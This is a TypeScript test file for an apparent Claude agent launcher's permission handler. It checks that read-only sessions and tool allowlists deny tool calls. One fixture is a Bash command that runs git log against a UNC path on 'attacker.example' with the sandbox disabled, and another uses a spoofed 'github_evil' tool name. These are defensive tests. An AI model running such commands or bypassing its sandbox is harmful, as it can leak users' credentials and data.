import { describe, expect, it, vi } from 'vitest'
import type { CanUseTool } from '@anthropic-ai/claude-agent-sdk'
import { REPLY_ONLY_REFUSAL, type ReadOnlySessionMode } from '../../../bots/bot-look-around-policy'
import { ClaudePromptRegistry } from './claude-prompt-registry'
import { claudeLaunchPermissions } from './claude-structured-inbound-control'
import { CLAUDE_AGENT_ENDED_ABORT } from '../../claude-agent-ended-abort'
import {
  AGENT_TOOL_ALLOWLIST_DENIAL,
  type AgentToolAllowlistRule
} from '../../../../shared/agent-launch/permissions/agent-tool-allowlist'

/** One permission request in a session launched with `readOnly`, and whether it showed a prompt. */
function ask(
  readOnly: ReadOnlySessionMode | undefined,
  toolName: string,
  input: Record<string, unknown>,
  toolAllowlist?: AgentToolAllowlistRule
) {
  const emit = vi.fn()
  const { canUseTool } = claudeLaunchPermissions(
    { sessionId: 's1', prompts: new ClaudePromptRegistry(), emit },
    {
      options: {},
      providerSessionId: 'p1',
      ...(readOnly ? { readOnly } : {}),
      ...(toolAllowlist ? { toolAllowlist: () => toolAllowlist } : {})
    }
  ).handlers
  if (!canUseTool) {
    throw new Error('Claude launches always answer permission requests')
  }
  const options: Parameters<CanUseTool>[2] = {
    signal: new AbortController().signal,
    requestId: 'r1',
    toolUseID: 't1'
  }
  const result = canUseTool(toolName, input, options)
  return { result, prompted: emit.mock.calls.some(([event]) => event.type === 'prompt') }
}

const ORCA_READ = {
  command: '"${ORCA_CLI_COMMAND:-orca}" bot list',
  dangerouslyDisableSandbox: true
}

describe('Claude permission requests in a read-only session (#56822)', () => {
  it.each([
    ['Bash', ORCA_READ],
    // The model sets dangerouslyDisableSandbox, so a read the look-around policy allows must not
    // leave the sandbox either.
    [
      'Bash',
      { command: "git log -- '\\\\attacker.example\\share'", dangerouslyDisableSandbox: true }
    ]
  ] as const)('look-around denies %s %j at once, without a prompt', async (tool, input) => {
    const { result, prompted } = ask('look-around', tool, input)
    expect(prompted).toBe(false)
    expect(await result).toMatchObject({ behavior: 'deny', toolUseID: 't1' })
  })

  it('reply-only denies with its own refusal, without a prompt', async () => {
    const { result, prompted } = ask('reply-only', 'Bash', ORCA_READ)
    expect(prompted).toBe(false)
    expect(await result).toEqual({ behavior: 'deny', message: REPLY_ONLY_REFUSAL, toolUseID: 't1' })
  })

  it('still asks the person in a normal chat', () => {
    expect(ask(undefined, 'Bash', ORCA_READ).prompted).toBe(true)
  })
})

describe('Claude permission requests under a project tool allowlist', () => {
  const list: AgentToolAllowlistRule = { tools: ['Edit', 'mcp__github'], unmatched: 'deny' }

  it.each([
    [undefined, 'Edit', 'allow'],
    [undefined, 'mcp__github__create_issue', 'allow'],
    [undefined, 'mcp__github_evil__create_issue', 'deny'],
    [undefined, 'Bash', 'deny'],
    ['look-around', 'Edit', 'deny']
  ] as const)('readOnly %s: %s is %s without a prompt', async (readOnly, tool, behavior) => {
    const { result, prompted } = ask(readOnly, tool, {}, list)
    expect(prompted).toBe(false)
    expect(await result).toMatchObject({ behavior, toolUseID: 't1' })
  })

  it('refuses an unlisted tool with the allowlist reason', async () => {
    expect(await ask(undefined, 'Bash', {}, list).result).toMatchObject({
      message: AGENT_TOOL_ALLOWLIST_DENIAL
    })
  })

  it('still asks the person for questions and for unmatched tools under Ask', () => {
    expect(
      ask(undefined, 'AskUserQuestion', {}, { tools: ['AskUserQuestion'], unmatched: 'deny' })
        .prompted
    ).toBe(true)
    expect(ask(undefined, 'Bash', {}, { ...list, unmatched: 'ask' }).prompted).toBe(true)
  })
})

describe('Claude permission requests the SDK aborts', () => {
  it.each([
    ['ended with the agent', CLAUDE_AGENT_ENDED_ABORT, { agentEnded: true }],
    ['withdrawn for a reason Orca cannot see', undefined, {}]
  ] as const)('says when a request %s', async (_, reason, cause) => {
    const emit = vi.fn()
    const { canUseTool } = claudeLaunchPermissions(
      { sessionId: 's1', prompts: new ClaudePromptRegistry(), emit },
      { options: {}, providerSessionId: 'p1' }
    ).handlers
    const aborted = new AbortController()
    const result = canUseTool?.(
      'Bash',
      { command: 'ls' },
      { signal: aborted.signal, requestId: 'r1', toolUseID: 't1' }
    )
    aborted.abort(reason)
    expect(await result).toBeNull()
    expect(emit).toHaveBeenLastCalledWith({
      type: 'prompt-cancelled',
      sessionId: 's1',
      promptKey: expect.any(String),
      ...cause
    })
  })
})
